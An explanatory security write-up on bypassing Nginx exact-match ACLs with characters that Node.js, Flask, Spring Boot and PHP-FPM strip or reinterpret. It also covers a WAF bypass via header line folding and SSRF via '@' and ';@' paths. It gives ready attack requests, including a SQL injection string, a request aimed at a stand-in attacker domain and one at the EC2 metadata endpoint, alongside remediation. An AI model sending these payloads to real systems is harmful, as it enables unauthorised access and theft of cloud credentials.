# Nginx ACL Bypass via HTTP Parser Trim Inconsistencies

## Overview

Different backend frameworks strip different invisible characters from URL paths. Nginx normalizes before ACL checks but misses characters backends strip. Send URL Nginx sees as different from protected path (ACL skips) → backend normalizes to exact protected path → serves protected resource.

Nginx `location = /admin { deny all; }` uses exact matching. `/admin\xa0` → Nginx sees different path (no ACL) → backend strips `\xa0` → serves `/admin`.

## Indicators of Vulnerability

- Nginx reverse proxy in front of Node.js, Flask, Spring Boot, or PHP-FPM
- ACL rules use exact location matching (`location = /path { deny all; }`)
- Backend framework strips invisible/control characters
- PHP-FPM with `fastcgi_pass` pattern matching `.php` extension

## Bypass Characters by Backend

### Node.js / Express

Node.js strips `\x09` (tab), `\xa0` (non-breaking space), `\x0c` (form feed).

| Nginx Version | Bypass Characters |
|---|---|
| 1.22.0 | `\xA0` |
| 1.21.6 | `\xA0` |
| 1.20.2 | `\xA0`, `\x09`, `\x0C` |
| 1.18.0 – 1.16.1 | `\xA0`, `\x09`, `\x0C` |

Test: `GET /admin\xa0 HTTP/1.1`

### Flask (Python)

werkzeug strips: `\x85`, `\xA0`, `\x1F`, `\x1E`, `\x1D`, `\x1C`, `\x0C`, `\x0B`, `\x09`

| Nginx Version | Bypass Characters |
|---|---|
| 1.22.0 | `\x85`, `\xA0` |
| 1.21.6 | `\x85`, `\xA0` |
| 1.20.2 – 1.16.1 | `\x85`, `\xA0`, `\x1F`, `\x1E`, `\x1D`, `\x1C`, `\x0C`, `\x0B` |

Test: `GET /admin\x85 HTTP/1.1` (`%C2%85`)

### Spring Boot (Java)

Strips `\x09` (tab) and `\x3B` (semicolon).

| Nginx Version | Bypass Characters |
|---|---|
| 1.22.0 | `;` |
| 1.21.6 | `;` |
| 1.20.2 – 1.16.1 | `\x09`, `;` |

Test: `GET /admin; HTTP/1.1` or `GET /admin%09 HTTP/1.1`

### PHP-FPM via Nginx

PHP executes **first** `.php` in path. Nginx ACL checks full path.

```
Nginx ACL: location = /admin.php { deny all; }
Bypass: GET /admin.php/index.php HTTP/1.1  →  PHP executes admin.php
```

Requires second `.php` file (e.g., `index.php`) to exist.

## AWS WAF Bypass via HTTP Line Folding

Servers implement HTTP/1.1 line folding (continuation `\x09`/`\x20` lines = single header). AWS WAF may not fold when inspecting.

```http
GET / HTTP/1.1
Host: target.example.com
X-Query: Value
	' or '1'='1' --
Connection: close
```

Node.js reassembles: `X-Query: Value\t' or '1'='1' --`; AWS WAF sees `X-Query: Value` only.

**Fixed by AWS WAF in 2022.**

## SSRF via Path Parsing

### Flask SSRF via `@`

Flask accepts `@` before first `/`. If proxy code:
```python
return get(f'{SITE_NAME}{path}').content
# SITE_NAME = 'https://google.com' (no trailing slash)
```

`GET @evildomain.com/ HTTP/1.1` → `https://google.com@evildomain.com/` (user:pass@host) → resolves to `evildomain.com`.

EC2 metadata: `GET @169.254.169.254/latest/meta-data/`

### Spring Boot SSRF via `;@`

Spring accepts `;` before first `/`. `GET ;@evil.com/url HTTP/1.1` enables SSRF when `getRequestURI()` concatenated.

## Remediation

```nginx
# Vulnerable — exact match
location = /admin { deny all; }

# Fixed — regex blocks /admin with any suffix
location ~* ^/admin { deny all; }
```

For proxy code: always include trailing slash after domain name.

## Key Takeaways

- Nginx exact-match ACL bypassed when backend strips chars Nginx doesn't normalize
- Bypass chars differ per framework — Node.js, Flask, Spring, PHP-FPM each have unique sets
- PHP-FPM path-info execution (first `.php` wins) is structurally different bypass, no invisible chars needed
- HTTP line folding creates WAF bypass where continuation lines reassembled by backend, not WAF
- SSRF via `@`/`;@` only when proxy concatenates SITE_NAME + path without trailing slash
